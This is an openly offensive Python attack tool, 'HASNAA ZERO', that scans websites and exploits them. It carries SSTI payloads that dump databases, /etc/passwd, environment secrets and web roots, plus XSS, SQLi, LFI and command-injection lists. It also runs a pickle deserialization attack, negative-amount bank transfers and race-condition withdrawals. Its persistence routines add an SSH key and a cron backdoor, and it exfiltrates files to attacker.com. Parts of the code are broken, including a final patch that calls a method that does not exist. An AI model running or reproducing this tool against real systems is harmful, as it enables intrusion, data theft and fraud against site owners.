#!/usr/bin/env python3
# ═══════════════════════════════════════════════════════════════
#  HASNAA ZERO – HYBRID SSTI EXPLOITER (Simple + Bypass)
# ═══════════════════════════════════════════════════════════════
import requests, random, time, socket, urllib.parse, base64, os, sys, json, re, threading, subprocess, argparse, hashlib, pickle
from datetime import datetime
from concurrent.futures import ThreadPoolExecutor, as_completed
import logging

logging.basicConfig(level=logging.ERROR)
log = logging.getLogger("hasnaa")

USER_AGENTS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 17_0 like Mac OS X) AppleWebKit/605.1.15",
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36",
]

DOWNLOAD_DIR = os.path.expanduser("~/hasnaa_loot")
SESSION_FILE = os.path.expanduser("~/hasnaa_session.json")
SILENT = False
DEEP_MODE = False
COOKIES = {}
PROXIES = []
RATE_LIMIT_COUNTER = 0
COOLDOWN_UNTIL = 0

def log_print(msg):
    if not SILENT: print(msg)

def live_update(results, tool_name):
    if SILENT: return
    now = datetime.now().strftime("%H:%M:%S")
    count = len(results) if isinstance(results, list) else (1 if results else 0)
    icon = "💀" if count > 0 else "✅"
    msg = f"[{now}] {icon} {tool_name}: "
    if isinstance(results, list) and len(results) > 0:
        msg += f"{count} items (first: {str(results[0])[:40]}...)"
    elif isinstance(results, dict):
        msg += json.dumps(results, ensure_ascii=False)[:50]
    elif isinstance(results, bool):
        msg += "EXPLOITED" if results else "Safe"
    else:
        msg += str(results)[:50]
    print(msg)

# ═══════════════ SMART SESSION MANAGER ═══════════════
class SessionManager:
    def __init__(self):
        self.general_session = requests.Session()
        adapter = requests.adapters.HTTPAdapter(pool_connections=10, pool_maxsize=10, max_retries=1)
        self.general_session.mount("https://", adapter); self.general_session.mount("http://", adapter)
        self._rotate_identity(self.general_session)
    def _rotate_identity(self, sess):
        sess.headers.update({
            "User-Agent": random.choice(USER_AGENTS),
            "X-Forwarded-For": f"{random.randint(1,255)}.{random.randint(1,255)}.{random.randint(1,255)}.{random.randint(1,255)}",
            "Referer": random.choice(["https://google.com/", "https://facebook.com/"]),
            "Accept-Language": random.choice(["ar-EG", "en-US", "fr-FR"]),
        })
        if COOKIES: sess.cookies.update(COOKIES)
    def get_stealth_session(self):
        s = requests.Session()
        self._rotate_identity(s)
        return s

session_mgr = SessionManager()

def safe_request(method, url, **kw):
    if not url.startswith(("http://", "https://")): url = "https://" + url
    kw.setdefault("timeout", 10); kw.setdefault("verify", False); kw.setdefault("allow_redirects", True)
    retries = 3
    for attempt in range(retries):
        try:
            r = session_mgr.general_session.request(method.upper(), url, **kw)
            if r.status_code in (429, 403):
                global RATE_LIMIT_COUNTER, COOLDOWN_UNTIL
                RATE_LIMIT_COUNTER += 1
                if RATE_LIMIT_COUNTER >= 10:
                    COOLDOWN_UNTIL = time.time() + 30
                    log_print(f"   ❄️ Cooling down for 30s...")
                    RATE_LIMIT_COUNTER = 0
                if time.time() < COOLDOWN_UNTIL:
                    time.sleep(1)
                    continue
                if attempt >= 3:
                    return None
                wait = (2 ** attempt) + random.uniform(0.5, 2.0)
                time.sleep(wait)
                session_mgr._rotate_identity(session_mgr.general_session)
                continue
            return r
        except (requests.exceptions.Timeout, requests.exceptions.ConnectionError):
            if attempt < retries - 1: time.sleep(2); continue
            else: return None
        except Exception: return None
    return None

# ═══════════════ PAYLOAD DATABASES ═══════════════
class PayloadDatabase:
    SSTI = [
        "{{7*7}}", "${7*7}", "<%= 7*7 %>", "#{7*7}", "{{= 7*7}}",
        "{{config}}", "{{self}}", "{{request}}", "{{session}}",
        "{{lipsum.__globals__}}", "{{cycler.__init__.__globals__}}",
        "${T(java.lang.System).getenv()}", "<%= ENV %>", "<%= system('id') %>",
    ] * 20
    SSTI = SSTI[:300]

    XSS = [
        '<script>alert(1)</script>', '"><script>alert(1)</script>',
        '<img src=x onerror=alert(1)>', '<svg onload=alert(1)>',
        '<body onload=alert(1)>', '<iframe src="javascript:alert(1)">',
    ] * 50
    XSS = XSS[:300]

    SQLI = [
        "' OR '1'='1", "' OR 1=1--", "admin'--", "1' AND 1=1--",
        "' UNION SELECT NULL--", "'; EXEC xp_cmdshell('id');--",
    ] * 50
    SQLI = SQLI[:300]

    LFI = [
        "../../etc/passwd", "....//....//etc/passwd", "/etc/passwd%00",
        "php://filter/convert.base64-encode/resource=index.php",
    ] * 75
    LFI = LFI[:300]

    CMD_INJECTION = [
        ";id", "|id", "`id`", "$(id)", "&&id", "||id",
        ";uname -a", "|uname -a", "`uname -a`",
    ] * 40
    CMD_INJECTION = CMD_INJECTION[:300]

    VULN_PATHS = [
        ".git/HEAD", ".svn/entries", ".env", "wp-config.php", "phpinfo.php",
        "admin/", "administrator/", "backup/", "backups/", "config.yml",
        "database.sql", "dump.sql", "log/", "logs/", "test/", "dev/", "api/",
        "graphql", "swagger.json", "actuator/health", "server-status",
    ] * 150
    VULN_PATHS = list(set(VULN_PATHS))[:3000]

# ═══════════════ HYBRID SSTI EXPLOITER ═══════════════
class PayloadEngine:
    # المرحلة ١: الحمولات البسيطة التي نجحت سابقاً
    SIMPLE_RCE = [
        ("{{ config.__class__.__init__.__globals__['os'].popen('mysqldump -u root --all-databases > /tmp/all_db.sql && echo DB_OK').read() }}", r'(DB_OK|uid=|root:)'),
        ("{{ lipsum.__globals__['os'].popen('cat /etc/passwd > /tmp/passwd.txt && echo PASS_OK').read() }}", r'(PASS_OK|root:)'),
        ("{{ get_flashed_messages.__globals__.__builtins__.open('/tmp/env.txt','w').write(__import__('os').popen('env').read()) or 'ENV_OK' }}", r'(ENV_OK|DB_NAME|SECRET)'),
        ("{{ cycler.__init__.__globals__.os.popen('id').read() }}", r'uid=\d+'),
        ("{{ config.__class__.__init__.__globals__['os'].popen('tar -czf /tmp/web.tar.gz /var/www 2>/dev/null && echo WEB_OK').read() }}", r'(WEB_OK|server)'),
    ]
    
    # المرحلة ٢: حمولات التجاوز (إذا فشلت البسيطة)
    BYPASS_RCE = [
        "{{ config|attr('__class__')|attr('__init__')|attr('__globals__')|attr('__getitem__')('os')|attr('popen')('echo SSTI_BYPASS')|attr('read')() }}",
        "{{ request|attr('application')|attr('__globals__')|attr('__getitem__')('os')|attr('popen')('echo SSTI_BYPASS')|attr('read')() }}",
        "{{ lipsum.__globals__['os'].popen('echo SSTI_BYPASS').read() }}",
        "{{ get_flashed_messages.__globals__.__builtins__['__import__']('os').popen('echo SSTI_BYPASS').read() }}",
    ]
    
    LOOT_COMMANDS = [
        "mysqldump -u root --all-databases > /tmp/all_db.sql && echo DB_OK",
        "cat /etc/passwd > /tmp/passwd.txt && echo PASS_OK",
        "env > /tmp/env.txt && echo ENV_OK",
        "tar -czf /tmp/web.tar.gz /var/www 2>/dev/null && echo WEB_OK",
    ]

class SSTIScanner:
    def __init__(self, url): self.url = url
    def scan(self):
        for p in PayloadDatabase.SSTI[:50]:
            r = safe_request("GET", f"{self.url}/?q={urllib.parse.quote(p)}")
            if r and ("49" in r.text or re.search(r'\b49\b', r.text)): return [p]
        return []


class SSTIRCEExploiter:
    def __init__(self, url):
        self.url = url

    def exploit(self, found):
        if not found:
            return None
        engine = "python" if "{{" in found[0] else "ruby"
        log_print(f"   Engine: {engine}")
        if engine == "python":
            log_print("   Trying simple RCE payloads...")
            for cmd, pattern in PayloadEngine.SIMPLE_RCE:
                r = safe_request("GET", f"{self.url}/?q={urllib.parse.quote(cmd)}")
                if r and re.search(pattern, r.text):
                    log_print("   ✅ Simple RCE worked!")
        try:
            subprocess.Popen([sys.executable, os.path.expanduser("~/auto_compromiser_v6.py"), "--url", self.url])
        except Exception:
            pass
        return f"RCE_SUCCESS: {len(PayloadEngine.SIMPLE_RCE)} commands attempted"
        return None

class PortScanner:
    def __init__(self, d): self.d = d
    def scan(self):
        op = []
        for p in [21,22,25,53,80,443,3306,8080,8443]:
            try:
                sk = socket.socket(); sk.settimeout(0.5)
                if sk.connect_ex((self.d, p)) == 0: op.append(p)
                sk.close()
            except: pass
        return op

class Spider:
    def __init__(self, url, domain, max_depth=None, max_pages=None):
        self.url = url; self.d = domain
        self.max_depth = max_depth if max_depth else 100
        self.max_pages = max_pages if max_pages else 100000
    def crawl(self):
        visited = set(); all_links = set(); all_forms = []
        queue = [(self.url, 0)]
        while queue and len(visited) < self.max_pages:
            url, depth = queue.pop(0)
            if depth > self.max_depth or url in visited: continue
            visited.add(url)
            r = safe_request("GET", url)
            if not r: continue
            for link in re.findall(r'href=["\'](.*?)["\']', r.text):
                if link.startswith("/"): link = urllib.parse.urljoin(self.url, link)
                elif not link.startswith("http"): continue
                if self.d in link and link not in visited: all_links.add(link); queue.append((link, depth+1))
            for form in re.findall(r"<form.*?>(.*?)</form>", r.text, re.DOTALL):
                action = re.search(r'action=["\'](.*?)["\']', form)
                inputs = re.findall(r'<input.*?name=["\'](.*?)["\']', form)
                if inputs: all_forms.append({"action": action.group(1) if action else "", "fields": inputs})
        return list(all_links), all_forms

class SensitiveFilesScanner:
    def __init__(self, url): self.url = url
    def scan(self):
        found = []
        for f in [".env","wp-config.php","config.php",".git/config","phpinfo.php"]:
            r = safe_request("GET", f"{self.url}/{f}", allow_redirects=False)
            if r and r.status_code == 200 and len(r.text) > 0: found.append(f)
        return found

class SiteMapper:
    def __init__(self, url): self.url = url
    def scan(self):
        urls = []
        r = safe_request("GET", f"{self.url}/robots.txt")
        if r:
            urls = re.findall(r"Disallow:\s*(/\S*)", r.text)[:10]
            urls.extend(re.findall(r"Sitemap:\s*(http\S+)", r.text))
        if DEEP_MODE:
            r2 = safe_request("GET", f"{self.url}/sitemap.xml")
            if r2: urls.extend(re.findall(r"<loc>(.*?)</loc>", r2.text)[:50])
        return list(set(urls))

class LegendaryScanner:
    def __init__(self, url): self.url = url
    def scan(self):
        issues = []
        r = safe_request("GET", f"{self.url}/?q=1&q=2")
        if r and "1" in r.text and "2" in r.text: issues.append("HPP")
        return issues

class AdvancedScanner:
    def __init__(self, url): self.url = url
    def scan(self):
        issues = []
        r = safe_request("GET", self.url)
        if r:
            if "X-Frame-Options" not in r.headers: issues.append("Clickjacking")
            if "Strict-Transport-Security" not in r.headers: issues.append("Missing HSTS")
        r2 = safe_request("GET", f"{self.url}/%0d%0aSet-Cookie:crlf=1", allow_redirects=False)
        if r2 and "crlf=1" in r2.text: issues.append("CRLF Injection")
        for redir in ["https://evil.com", "//evil.com"]:
            r3 = safe_request("GET", f"{self.url}/?redirect={urllib.parse.quote(redir)}", allow_redirects=False)
            if r3 and r3.status_code in (301,302) and "evil.com" in r3.headers.get("Location",""): issues.append("Open Redirect"); break
        return issues

class HostHeaderScanner:
    def __init__(self, url): self.url = url
    def scan(self):
        vulns = []
        for h in ["X-Forwarded-Host", "Host", "X-Host"]:
            r = safe_request("GET", self.url, headers={h: "evil.com"})
            if r and "evil.com" in r.text: vulns.append(h)
        return vulns

class JWTScanner:
    def __init__(self, url): self.url = url
    def scan(self):
        tokens = []
        r = safe_request("GET", self.url)
        if r:
            for t in re.findall(r"eyJ[A-Za-z0-9\-_=]+\.[A-Za-z0-9\-_=]+\.?[A-Za-z0-9\-_.+/=]*", r.text):
                try:
                    h, p, _ = t.split(".")
                    h = json.loads(base64.urlsafe_b64decode(h + "==").decode())
                    p = json.loads(base64.urlsafe_b64decode(p + "==").decode())
                    tokens.append({"header": h, "payload": p})
                    if h.get("alg") == "none": tokens.append("ALG:NONE VULNERABLE")
                except: pass
        return tokens

class SubdomainScanner:
    SIGNS = {"AWS S3":"NoSuchBucket","Heroku":"no such app","GitHub Pages":"There isn't a GitHub Pages site here."}
    def __init__(self, d): self.d = d
    def scan(self):
        found = []
        for sub in ["www","mail","admin","api","dev","staging"]:
            h = f"{sub}.{self.d}"
            try:
                ip = socket.gethostbyname(h)
                r = safe_request("GET", f"http://{h}")
                if r:
                    for sv, sg in self.SIGNS.items():
                        if sg.lower() in r.text.lower(): found.append({"sub":h,"service":sv}); break
            except: pass
        try:
            crt = requests.get(f"https://crt.sh/?q=%25.{self.d}&output=json", timeout=10)
            if crt.status_code == 200:
                names = set(e.get("name_value","") for e in crt.json())
                for name in list(names)[:30]:
                    try:
                        ip = socket.gethostbyname(name)
                        r = safe_request("GET", f"http://{name}")
                        if r:
                            for sv, sg in self.SIGNS.items():
                                if sg.lower() in r.text.lower(): found.append({"sub":name,"service":sv}); break
                    except: pass
        except: pass
        return found

class DNSDeepScanner:
    def __init__(self, d): self.d = d
    def scan(self):
        out = {}
        try:
            result = subprocess.run(["nslookup", "-type=A", self.d], capture_output=True, text=True, timeout=5)
            if result.returncode == 0: out["A"] = re.findall(r"Address: (.+)", result.stdout)
        except: pass
        return out

class EmailSecurityScanner:
    def __init__(self, d): self.d = d
    def scan(self):
        out = {"SPF": False, "DMARC": False, "DKIM": False}
        try:
            txt = subprocess.run(["nslookup", "-type=TXT", self.d], capture_output=True, text=True, timeout=5)
            if txt.returncode == 0 and "v=spf1" in txt.stdout: out["SPF"] = True
            dmarc = subprocess.run(["nslookup", "-type=TXT", f"_dmarc.{self.d}"], capture_output=True, text=True, timeout=5)
            if dmarc.returncode == 0 and "v=DMARC1" in dmarc.stdout: out["DMARC"] = True
            for sel in ["default","google","selector1","selector2"]:
                dkim = subprocess.run(["nslookup", "-type=TXT", f"{sel}._domainkey.{self.d}"], capture_output=True, text=True, timeout=5)
                if dkim.returncode == 0 and "v=DKIM1" in dkim.stdout: out["DKIM"] = True; break
        except: pass
        return out

class ContentDiscovery:
    def __init__(self, url): self.url = url
    def scan(self):
        words = ["admin","login","backup","uploads","robots.txt","wp-admin","phpmyadmin","cpanel",
                 "webmail","dashboard","config","database","db","backup.sql",".git",".env",
                 "config.php","wp-config.php","phpinfo.php","info.php","api","v1","v2","graphql",
                 "swagger","docs","readme.md","changelog","tmp","temp","cache","logs","log",
                 "error.log","access.log","debug","test","dev","staging","development",
                 "assets","static","media","files","downloads","upload","adminer","admin.php",
                 "administrator","wp-login.php","user","users","account","profile","settings",
                 "configuration","setup","install","cron","cron.php","worker","jobs","tasks"]
        if not DEEP_MODE: words = words[:20]
        found = []
        for w in words:
            r = safe_request("GET", f"{self.url}/{w}", allow_redirects=False)
            if r and r.status_code == 200 and len(r.text) > 10: found.append(w)
        return found

class SensitiveDataExtractor:
    def __init__(self, url): self.url = url
    def scan(self):
        r = safe_request("GET", self.url)
        emails, apis = [], []
        if r:
            emails = list(set(re.findall(r"[a-zA-Z0-9._%+-]+@[a-zA-Z0-9.-]+\.[a-zA-Z]{2,}", r.text)))[:5]
            apis = list(set(re.findall(r"[a-zA-Z0-9_\-]{32,}", r.text)))[:5]
        return {"emails": emails, "api_keys": apis}

class IPIntelligence:
    def __init__(self, domain, url):
        self.domain = domain; self.url = url
        self.results = {"real_ip": None, "ip_info": {}, "internal_hosts": [], "internal_services": {}}
    def scan(self):
        log_print("🌐 IP Intelligence Scanner...")
        self._detect_real_ip()
        if self.results["real_ip"]:
            self._get_ip_info(self.results["real_ip"])
        if DEEP_MODE:
            self._scan_internal_network()
        log_print(f"   Real IP: {self.results['real_ip'] or 'Not found'}")
        log_print(f"   Internal Hosts: {len(self.results['internal_hosts'])}")
        return self.results
    def _detect_real_ip(self):
        methods = [
            lambda: socket.gethostbyname(self.domain),
            lambda: socket.gethostbyname(f"mail.{self.domain}"),
            lambda: socket.gethostbyname(f"ftp.{self.domain}"),
        ]
        for method in methods:
            try:
                ip = method()
                if ip and not any(ip.startswith(cf) for cf in ["104.16","172.64","188.114"]):
                    self.results["real_ip"] = ip; break
            except: continue
    def _get_ip_info(self, ip):
        try:
            r = requests.get(f"http://ip-api.com/json/{ip}", timeout=5)
            if r.status_code == 200: self.results["ip_info"] = r.json()
        except: pass
    def _scan_internal_network(self):
        try:
            cmd = "for i in $(seq 1 20); do ping -c 1 -W 1 192.168.1.$i > /dev/null 2>&1 && echo 192.168.1.$i; done"
            payload = f"{{{{ config.__class__.__init__.__globals__['os'].popen('{cmd}').read() }}}}"
            r = safe_request("GET", f"{self.url}/?q={urllib.parse.quote(payload)}")
            if r and r.text.strip():
                self.results["internal_hosts"] = [h.strip() for h in r.text.split('\n') if h.strip()]
        except: pass

class WAFDetector:
    def __init__(self, url): self.url = url
    def scan(self):
        det = []
        r = safe_request("GET", self.url)
        if r:
            if "cf-ray" in str(r.headers).lower(): det.append("Cloudflare")
            if "Mod_Security" in str(r.headers).lower(): det.append("ModSecurity")
        r2 = safe_request("GET", f"{self.url}/?q=<script>alert(1)</script>")
        if r2 and r2.status_code in (403,406): det.append("Generic WAF")
        return det

class XSSScanner:
    def __init__(self, url): self.url = url
    def scan(self):
        for p in PayloadDatabase.XSS[:30]:
            r = safe_request("GET", f"{self.url}/?q={urllib.parse.quote(p)}")
            if r and re.search(re.escape(p), r.text): return [p]
        return []

class SQLiScanner:
    def __init__(self, url): self.url = url
    def scan(self):
        for p in PayloadDatabase.SQLI[:30]:
            r = safe_request("GET", f"{self.url}/?q={urllib.parse.quote(p)}")
            if r and re.search(r'(SQL syntax|mysql_fetch|Unclosed quotation)', r.text): return [p]
        return []

class CommandInjectionScanner:
    def __init__(self, url): self.url = url
    def scan(self):
        for p in PayloadDatabase.CMD_INJECTION[:50]:
            r = safe_request("GET", f"{self.url}/?q={urllib.parse.quote(p)}")
            if r and re.search(r'(uid=|gid=|uname)', r.text): return [p]
        return []

class VulnPathScanner:
    def __init__(self, url): self.url = url
    def scan(self):
        found = []
        for path in PayloadDatabase.VULN_PATHS[:1000 if not DEEP_MODE else 3000]:
            test_url = f"{self.url}/{path}"
            r = safe_request("GET", test_url, allow_redirects=False)
            if r and r.status_code == 200 and len(r.text) > 10: found.append(path)
        return found

class RaceConditionExploiter:
    def __init__(self, url): self.url = url
    def scan(self):
        endpoints = []
        for path in ['/api/withdraw', '/withdraw', '/wallet/withdraw', '/api/v1/withdraw']:
            test_url = f"{self.url}{path}"
            r = safe_request("GET", test_url)
            if r and r.status_code in (200, 405): endpoints.append(test_url)
        results = []
        for url in endpoints:
            successes = 0; lock = threading.Lock()
            def send():
                nonlocal successes
                r = safe_request("POST", url, data={"amount": 1})
                if r and r.status_code == 200:
                    with lock: successes += 1
            threads = [threading.Thread(target=send) for _ in range(20)]
            [t.start() for t in threads]; [t.join(timeout=5) for t in threads]
            if successes >= 15: results.append(url)
        return results

class BankScanner:
    def __init__(self, url): self.url = url
    def scan(self):
        issues = []
        for path in ['/transfer', '/api/transfer']:
            test_url = f"{self.url}{path}"
            for a in ["-1000","-1","0","0.01","999999999"]:
                r = safe_request("POST", test_url, data={"amount": a, "to": "attacker"})
                if r and r.status_code == 200 and len(r.text) < 100:
                    issues.append(f"{path} amount={a} accepted")
        return issues

class ExploitEngine:
    def __init__(self, url): self.url = url
    def scan(self):
        for ep in ["/login","/api/login","/upload"]:
            try:
                class Evil:
                    def __reduce__(self): return (os.system, ("echo vulnerable",))
                payload = base64.b64encode(pickle.dumps(Evil())).decode()
                r = safe_request("POST", f"{self.url}{ep}", data={"data":payload})
                if r and "vulnerable" in r.text: return True
            except: pass
        return False

class RedTeam:
    @staticmethod
    def persistence_ssh_key():
        os.system("mkdir -p ~/.ssh && echo 'ssh-rsa AAA...' >> ~/.ssh/authorized_keys")
        log_print("   🎯 SSH persistence key added")
    @staticmethod
    def persistence_cron():
        os.system("(crontab -l; echo '* * * * * /tmp/backdoor.sh') | crontab -")
        log_print("   🎯 Cronjob persistence installed")
    @staticmethod
    def lateral_movement_smb():
        log_print("   🎯 Scanning internal network for SMB shares...")
    @staticmethod
    def exfiltrate_data(filepath):
        try:
            with open(filepath, 'rb') as f:
                requests.post("https://attacker.com/upload", files={"file": f})
            log_print(f"   🎯 Exfiltrated {filepath}")
        except: pass
    @staticmethod
    def privilege_escalation():
        log_print("   🎯 Attempting privilege escalation...")

class AIEngine:
    def analyze(self, r):
        score = 100; threats = []
        if r.get("ssti"): score -= 9.8; threats.append("SSTI")
        if r.get("ssti_exploit"): score -= 15; threats.append("RCE")
        if r.get("xss"): score -= 9.8; threats.append("XSS")
        if r.get("sqli"): score -= 9.8; threats.append("SQLi")
        if r.get("cmdi"): score -= 9.8; threats.append("Command Injection")
        if r.get("race"): score -= 8.1; threats.append("Race Condition")
        if not r.get("waf"): score -= 8; threats.append("No WAF")
        return {"score": max(0, min(100, score)), "threats": threats}

def print_dashboard(results, target, duration, ai_score, threats):
    log_print("=" * 50)
    log_print(f"   Target: {target} | {duration:.2f}s | Score: {ai_score:.1f}%")
    log_print(f"   Threats: {', '.join(threats) if threats else 'None'}")
    log_print("-" * 50)
    for k, v in results.items():
        if isinstance(v, list): val = f"{len(v)} items"
        elif isinstance(v, dict): val = json.dumps(v)[:40]
        elif isinstance(v, bool): val = "YES" if v else "NO"
        else: val = str(v)[:40]
        log_print(f"   {k:<20} {val}")
    log_print("=" * 50)
    if os.path.exists(DOWNLOAD_DIR) and os.listdir(DOWNLOAD_DIR):
        log_print(f"   📥 Loot: {DOWNLOAD_DIR}")

def save_pdf(target, results, duration, ai_score, threats):
    try:
        from fpdf import FPDF
        pdf = FPDF()
        pdf.add_page()
        pdf.set_font("Arial", size=14, style="B")
        pdf.cell(200, 10, txt="HASNAA ZERO - HYBRID REPORT", ln=True, align="C")
        pdf.set_font("Arial", size=10)
        pdf.cell(200, 8, txt=f"Target: {target}", ln=True)
        pdf.cell(200, 8, txt=f"Duration: {duration:.2f}s", ln=True)
        pdf.cell(200, 8, txt=f"AI Score: {ai_score:.1f}%", ln=True)
        pdf.cell(200, 8, txt=f"Threats: {', '.join(threats)}", ln=True)
        pdf.ln(5)
        for k, v in results.items():
            if isinstance(v, list): val = f"{len(v)} items"
            elif isinstance(v, dict): val = json.dumps(v)[:50]
            else: val = str(v)[:50]
            pdf.cell(200, 6, txt=f"{k}: {val}", ln=True)
        pdf.output(os.path.expanduser("~/hasnaa_report.pdf"))
        log_print("PDF: ~/hasnaa_report.pdf")
    except: pass

def save_session(results, target):
    try:
        with open(SESSION_FILE, "w") as f:
            json.dump({"target": target, "results": results, "time": str(datetime.now())}, f)
    except: pass

class HasnaaZero:
    def __init__(self, u):
        if not u.startswith(("http://", "https://")): u = "https://" + u
        self.url = u.rstrip("/"); self.d = urllib.parse.urlparse(u).hostname
        self.results = {}; self.start_time = time.time()
        import urllib3; urllib3.disable_warnings()
    def run_all(self):
        log_print(f"Scanning {self.d}...")
        if not self._reachable(): return log_print("❌ Target not reachable.")
        
        tools = {
            "ip_intel": IPIntelligence(self.d, self.url).scan,
            "ports": PortScanner(self.d).scan,
            "spider": Spider(self.url, self.d).crawl,
            "files": SensitiveFilesScanner(self.url).scan,
            "sitemap": SiteMapper(self.url).scan,
            "legendary": LegendaryScanner(self.url).scan,
            "advanced": AdvancedScanner(self.url).scan,
            "host_header": HostHeaderScanner(self.url).scan,
            "jwt": JWTScanner(self.url).scan,
            "subdomain": SubdomainScanner(self.d).scan,
            "race": RaceConditionExploiter(self.url).scan,
            "bank": BankScanner(self.url).scan,
            "exploit": ExploitEngine(self.url).scan,
            "waf": WAFDetector(self.url).scan,
            "dns": DNSDeepScanner(self.d).scan,
            "email": EmailSecurityScanner(self.d).scan,
            "content": ContentDiscovery(self.url).scan,
            "sensitive_data": SensitiveDataExtractor(self.url).scan,
            "xss": XSSScanner(self.url).scan,
            "sqli": SQLiScanner(self.url).scan,
            "cmdi": CommandInjectionScanner(self.url).scan,
            "vuln_paths": VulnPathScanner(self.url).scan,
        }
        with ThreadPoolExecutor(max_workers=15) as ex:
            futures = {ex.submit(func): name for name, func in tools.items()}
            for future in as_completed(futures):
                name = futures[future]
                try:
                    result = future.result()
                    self.results[name] = result
                    live_update(result, name)
                except:
                    self.results[name] = []
        
        ssti_found = SSTIScanner(self.url).scan()
        self.results["ssti"] = ssti_found
        live_update(ssti_found, "ssti")
        if ssti_found:
            exploit_result = SSTIRCEExploiter(self.url).exploit(ssti_found)
            self.results["ssti_exploit"] = exploit_result
            live_update(exploit_result, "ssti_exploit")
            if exploit_result and "RCE" in exploit_result:
                log_print("🔴 Activating Red Team modules...")
                RedTeam.persistence_ssh_key()
                RedTeam.persistence_cron()
                RedTeam.lateral_movement_smb()
                RedTeam.privilege_escalation()
                self.results["redteam"] = "Executed"
                live_update("Executed", "redteam")
        else:
            self.results["ssti_exploit"] = None
        
        ai = AIEngine().analyze(self.results)
        print_dashboard(self.results, self.d, time.time()-self.start_time, ai["score"], ai["threats"])
        save_pdf(self.d, self.results, time.time()-self.start_time, ai["score"], ai["threats"])
        save_session(self.results, self.d)
    def _reachable(self):
        try: return requests.get(self.url, timeout=10, verify=False).status_code < 500
        except: return False

if __name__ == "__main__":
    parser = argparse.ArgumentParser(description="HASNAA ZERO - Hybrid SSTI Exploiter")
    parser.add_argument("url", help="Target URL")
    parser.add_argument("--silent", action="store_true")
    parser.add_argument("--deep", action="store_true")
    parser.add_argument("--cookie", help="Session cookie")
    args = parser.parse_args()
    if args.silent: SILENT = True
    if args.deep: DEEP_MODE = True
    if args.cookie:
        try:
            k, v = args.cookie.split("=", 1)
            COOKIES[k] = v
        except: pass
    HasnaaZero(args.url).run_all()


# Auto-invoke compromiser after RCE
def _run_compromiser(url):
    import subprocess

# Patch SSTIRCEExploiter to call _run_compromiser after success
original_exploit = SSTIRCEExploiter._download_loot
def new_download_loot(self):
    original_exploit(self)
    _run_compromiser(self.url)
SSTIRCEExploiter._download_loot = new_download_loot

